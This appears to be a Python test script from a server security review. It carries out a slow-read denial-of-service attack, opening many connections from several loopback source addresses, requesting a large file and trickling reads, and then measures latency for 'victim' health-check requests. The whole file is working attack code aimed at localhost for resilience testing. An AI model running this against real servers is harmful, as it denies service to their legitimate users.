#!/usr/bin/env python3
"""Trickle-read exhaustion (independent rc.2 review).
Opens N connections spread over source addresses 127.0.0.2..(1+A), each
requesting a large file and then reading CHUNK bytes every PERIOD seconds
(so every connection keeps making progress). After a warm-up, victims from
127.0.0.200 request /healthz; prints per-victim status and latency and the
attacker's aggregate read rate.
Args: port bigpath n addrs chunk period victims"""
import socket, sys, time, json, threading
port, big, n, addrs, chunk, period, victims = int(sys.argv[1]), sys.argv[2], int(sys.argv[3]), int(sys.argv[4]), int(sys.argv[5]), float(sys.argv[6]), int(sys.argv[7])
conns, total, lock, stop = [], [0], threading.Lock(), [False]
for i in range(n):
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 4096)
    s.bind((f"127.0.0.{2 + i % addrs}", 0)); s.connect(("127.0.0.1", port))
    s.sendall(f"GET {big} HTTP/1.1\r\nHost: x\r\n\r\n".encode()); conns.append(s)
closed = []
def reader(s):
    s.settimeout(1)
    while not stop[0]:
        got = 0
        try:
            while got < chunk:
                d = s.recv(chunk - got)
                if not d:
                    with lock: closed.append(1)
                    return
                got += len(d)
        except socket.timeout:
            pass
        except OSError:
            with lock: closed.append(1)
            return
        with lock: total[0] += got
        time.sleep(period)
ts = [threading.Thread(target=reader, args=(c,), daemon=True) for c in conns]
for t in ts: t.start()
time.sleep(12)
t_start = time.time(); results = []
def victim(v):
    t0 = time.time()
    try:
        s = socket.socket(); s.bind(("127.0.0.200", 0)); s.settimeout(120); s.connect(("127.0.0.1", port))
        s.sendall(b"GET /healthz HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        r = s.recv(200).split(b"\r\n")[0].decode() or "closed without response"
    except Exception as e:
        r = f"error: {e}"
    with lock: results.append({"victim": v, "status": r, "latency_s": round(time.time() - t0, 1)})
vt = [threading.Thread(target=victim, args=(v,)) for v in range(victims)]
for t in vt: t.start()
for t in vt: t.join()
results.sort(key=lambda r: r["latency_s"])
elapsed = time.time() - t_start
alive = n - len(closed)
stop[0] = True
print(json.dumps({"test": "trickle-read", "attacker_connections": n, "source_addresses": addrs, "chunk_bytes": chunk, "period_s": period,
  "attacker_read_rate_KiB_s": round(total[0] / 1024 / (12 + elapsed), 1), "attacker_connections_closed_by_server": len(closed), "attacker_connections_alive_at_end": alive, "victims": results}))
